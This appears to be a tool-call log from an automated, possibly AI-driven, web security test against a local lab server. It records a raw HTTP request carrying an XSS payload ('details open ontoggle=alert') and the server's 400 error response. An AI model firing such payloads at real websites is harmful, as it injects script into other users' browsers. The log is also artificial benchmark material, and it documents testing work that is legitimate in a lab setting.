# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: raw_packet_details_space_xss
- **Call ID**: 3EL3tlprFOOq38FoOcpptT8utTE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
packet: |
    GET /page?name=<details open ontoggle=alert('XSS')> HTTP/1.1
    Host: 127.0.0.1:32787
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32787/page?name=<details open ontoggle=alert('XSS')> (https=false)
[info] request packet (234 bytes):
GET /page?name=<details open ontoggle=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8


[info] remote 127.0.0.1:32787 is open
[info] dns: 160ns, connect: 169.845µs, server: 1.354471ms, total: 2.078775ms
[info] response: <head> (body size: 0)
[info] request packet [size:234] saved to /home/djx/yakit-projects/temp/http-request-2971749472.txt
[info] response packet [size:292] saved to /home/djx/yakit-projects/temp/http-response-1831214600.txt
[info] response packet (292 bytes):
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


[info] searching keyword pattern: XSS
[info] keyword match:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
                                                                                         ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 

``````````

## STDERR

(empty)
